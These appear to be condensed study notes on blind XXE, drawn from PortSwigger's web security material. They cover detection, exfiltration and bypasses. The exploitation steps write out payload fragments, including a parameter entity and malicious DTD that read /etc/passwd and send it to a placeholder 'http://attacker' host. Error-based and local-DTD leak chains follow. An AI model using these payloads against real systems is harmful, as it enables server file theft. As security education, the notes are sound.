# Extracted: PortSwigger blind XXE
Source: 02-portswigger-blind-xxe.md | https://portswigger.net/web-security/xxe/blind

- Vuln type / sub-variant: blind XXE - OOB detection, OOB exfil via external DTD, error-based exfil, local-DTD repurposing (no OOB).
- Target type: app parses XML but does not reflect entity values (backend processors, async workers, converters).
- Recon signal: no reflection; detect via OOB callback to attacker host/Collaborator.
- Root cause: external-entity resolution enabled but output not reflected.
- Exploitation steps: (detect) `<!ENTITY % xxe SYSTEM "http://attacker"> %xxe;` -> DNS/HTTP hit. (exfil) host malicious.dtd with `%file`=/etc/passwd + dynamic `%eval`->`%exfiltrate SYSTEM 'http://attacker/?x=%file;'`; in-band `<!ENTITY % xxe SYSTEM "http://attacker/malicious.dtd"> %xxe;`. (error-based) `%error SYSTEM 'file:///nonexistent/%file;'` -> FileNotFound message leaks file. (local-DTD) hybrid internal+external DTD redefines an entity in a local DTD (e.g. /usr/share/yelp/dtd/docbookx.dtd) to run the error chain when OOB is blocked.
- Bypasses: parameter entities when general entities are blocked; FTP instead of HTTP for newline/large files; target /etc/hostname (no newlines) when /etc/passwd fails.
- Impact: file exfil / data disclosure with no reflection.
- Bounty: n/a (reference). Local-DTD technique = Sharoglazov, top-10 web hacking 2018 #7.
- Lesson: blindness is not safety - parameter entities + an external (or on-disk local) DTD turn a silent parser into a file-exfil channel; error messages are a data channel.
